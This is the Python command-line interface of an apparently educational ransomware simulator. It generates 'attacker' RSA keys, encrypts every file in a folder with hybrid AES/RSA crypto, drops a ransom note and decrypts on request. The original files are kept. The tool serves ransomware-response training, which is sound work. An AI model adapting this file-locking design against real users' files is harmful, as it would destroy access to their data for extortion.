"""Command-line interface for RansomVault-Lab.

Examples::

    ransomvault keygen
    ransomvault encrypt <folder> --pubkey attacker_public.pem
    ransomvault decrypt <folder> --privkey attacker_private.pem

    ransomvault encrypt <folder> --password
    ransomvault decrypt <folder> --keyfile recovery.rvkey
"""

from __future__ import annotations

import argparse
import getpass
import os
import sys

from . import constants as C
from . import crypto

RANSOM_NOTE = """=====================================================
        EDUCATIONAL SIMULATION - RANSOMVAULT-LAB
=====================================================

This is NOT real ransomware. It is a security-education toolkit.

The files in this folder have been "locked" (encrypted) using a
hybrid scheme - the same design real ransomware uses:

  - Each file is encrypted with a fresh AES-256-GCM key
  - Each AES key is wrapped with an RSA public key
  - The wrapped key is stored inside the {ext} file

  Locked files this run : {count}
  Encrypted extension  : {ext}
  {recovery}

HOW TO RECOVER (the defensive drill)
-------------------------------------
Recovery requires the RSA PRIVATE key - this is exactly why a victim
cannot decrypt their own files with just the public key.

  ransomvault decrypt <folder> --privkey attacker_private.pem

No payment is required. No data has been destroyed - the original files
are still on disk. This exists only so you can practice ransomware
response safely.

WHY THIS MATTERS
----------------
Real ransomware uses this exact hybrid crypto but keeps the private key on
the attacker's server and deletes your backups. The defense is the same
recovery principle - but it only works with the private key or a clean
backup. Keep offline backups.
=====================================================
"""


def cmd_keygen(args: argparse.Namespace) -> None:
    """Generate an RSA-4096 keypair (attacker_public.pem / attacker_private.pem)."""
    out_dir = os.path.abspath(args.out_dir)
    os.makedirs(out_dir, exist_ok=True)
    print(f"Generating RSA-{C.RSA_KEY_SIZE} keypair (this can take a moment)...")
    private_key, public_key = crypto.generate_rsa_keypair()

    priv_path = os.path.join(out_dir, C.PRIVKEY_NAME)
    pub_path = os.path.join(out_dir, C.PUBKEY_NAME)
    crypto.save_rsa_private_key(priv_path, private_key)
    crypto.save_rsa_public_key(pub_path, public_key)

    print(f"Private key (keep / use for recovery) -> {priv_path}")
    print(f"Public key  (distribute to encryptor)  -> {pub_path}")


def _resolve_encrypt_key(args: argparse.Namespace, folder: str):
    """Return (mode, kwargs, keyfile_path) for encryption."""
    if args.pubkey:
        return "hybrid", {"public_key": crypto.load_rsa_public_key(args.pubkey)}, None
    if args.keyfile:
        if os.path.exists(args.keyfile):
            return "symmetric", {"key": crypto.load_keyfile(args.keyfile)}, None
        key = crypto.generate_key()
        crypto.save_keyfile(args.keyfile, key)
        print(f"Generated recovery key -> {args.keyfile}")
        return "symmetric", {"key": key}, args.keyfile
    if args.password:
        return "symmetric", {"password": getpass.getpass("Password: ")}, None

    key = crypto.generate_key()
    keyfile_path = os.path.join(os.path.dirname(folder), C.KEYFILE_NAME)
    crypto.save_keyfile(keyfile_path, key)
    print(f"Generated recovery key -> {keyfile_path}")
    return "symmetric", {"key": key}, keyfile_path


def cmd_encrypt(args: argparse.Namespace) -> None:
    """Encrypt every file in a folder (originals are kept)."""
    folder = os.path.abspath(args.folder)
    if not os.path.isdir(folder):
        sys.exit(f"Error: '{folder}' is not a folder")

    mode, kwargs, keyfile_path = _resolve_encrypt_key(args, folder)
    print(f"Mode: {mode}")

    locked = 0
    for root, _dirs, files in os.walk(folder):
        for name in files:
            if name.endswith(C.LOCKED_EXT) or name == C.NOTE_NAME:
                continue
            in_path = os.path.join(root, name)
            out_path = in_path + C.LOCKED_EXT
            try:
                if mode == "hybrid":
                    crypto.encrypt_file_hybrid(in_path, out_path, kwargs["public_key"])
                else:
                    crypto.encrypt_file(in_path, out_path, **kwargs)
                locked += 1
            except Exception as exc:
                print(f"  failed: {in_path} ({exc})")

    if mode == "hybrid":
        recovery_line = f"Recovery needs private key : {C.PRIVKEY_NAME}"
    elif keyfile_path:
        recovery_line = f"Recovery key file         : {os.path.basename(keyfile_path)}"
    else:
        recovery_line = "Recovery needs             : the password"

    note_path = os.path.join(folder, C.NOTE_NAME)
    with open(note_path, "w") as fh:
        fh.write(RANSOM_NOTE.format(count=locked, ext=C.LOCKED_EXT, recovery=recovery_line))

    print(f"Locked {locked} file(s) in {folder}")
    print(f"Ransom note written -> {note_path}")


def cmd_decrypt(args: argparse.Namespace) -> None:
    """Decrypt every ``.rvlt`` file in a folder (restoring original names)."""
    folder = os.path.abspath(args.folder)
    if not os.path.isdir(folder):
        sys.exit(f"Error: '{folder}' is not a folder")

    private_key = None
    key = None
    password = None

    if args.privkey:
        private_key = crypto.load_rsa_private_key(args.privkey)
        print(f"Loaded RSA private key <- {args.privkey}")
    elif args.keyfile:
        key = crypto.load_keyfile(args.keyfile)
        print(f"Loaded recovery key <- {args.keyfile}")
    elif args.password:
        password = getpass.getpass("Password: ")

    recovered = 0
    failed = 0
    for root, _dirs, files in os.walk(folder):
        for name in files:
            if not name.endswith(C.LOCKED_EXT):
                continue
            in_path = os.path.join(root, name)
            out_path = in_path[: -len(C.LOCKED_EXT)]
            try:
                if private_key is not None:
                    crypto.decrypt_file_hybrid(in_path, out_path, private_key)
                else:
                    crypto.decrypt_file(in_path, out_path, key=key, password=password)
                recovered += 1
                print(f"  recovered: {out_path}")
            except Exception as exc:
                failed += 1
                print(f"  FAILED: {in_path} ({exc})")

    print(f"\nRecovered: {recovered}   Failed: {failed}")
    if failed:
        print("Failures usually mean a wrong key or a tampered file.")


def build_parser() -> argparse.ArgumentParser:
    """Construct the top-level argument parser."""
    parser = argparse.ArgumentParser(
        prog="ransomvault",
        description=(
            "RansomVault-Lab: an educational toolkit for studying modern file "
            "encryption and the ransomware crypto model (AES-256-GCM + RSA hybrid)."
        ),
    )
    parser.add_argument(
        "-V", "--version", action="version", version=f"ransomvault {crypto_pkg_version()}"
    )
    sub = parser.add_subparsers(dest="command", required=True, metavar="<command>")

    p_keygen = sub.add_parser("keygen", help="Generate an RSA-4096 keypair")
    p_keygen.add_argument("-o", "--out-dir", default=".", help="Output directory (default: .)")
    p_keygen.set_defaults(func=cmd_keygen)

    p_enc = sub.add_parser("encrypt", help="Encrypt every file in a folder")
    p_enc.add_argument("folder", help="Folder to encrypt")
    src = p_enc.add_mutually_exclusive_group()
    src.add_argument("--pubkey", metavar="PEM", help="RSA public key (hybrid mode)")
    src.add_argument("--keyfile", metavar="PATH", help="Symmetric key file")
    src.add_argument("--password", action="store_true", help="Prompt for a password (scrypt)")
    p_enc.set_defaults(func=cmd_encrypt)

    p_dec = sub.add_parser("decrypt", help="Decrypt every .rvlt file in a folder")
    p_dec.add_argument("folder", help="Folder to decrypt")
    src = p_dec.add_mutually_exclusive_group()
    src.add_argument("--privkey", metavar="PEM", help="RSA private key (hybrid mode)")
    src.add_argument("--keyfile", metavar="PATH", help="Symmetric key file")
    src.add_argument("--password", action="store_true", help="Prompt for a password (scrypt)")
    p_dec.set_defaults(func=cmd_decrypt)

    return parser


def crypto_pkg_version() -> str:
    from . import __version__ as _v

    return _v


def main(argv: list[str] | None = None) -> None:
    """Entry point for the ``ransomvault`` console script."""
    parser = build_parser()
    args = parser.parse_args(argv)
    args.func(args)


if __name__ == "__main__":
    main()
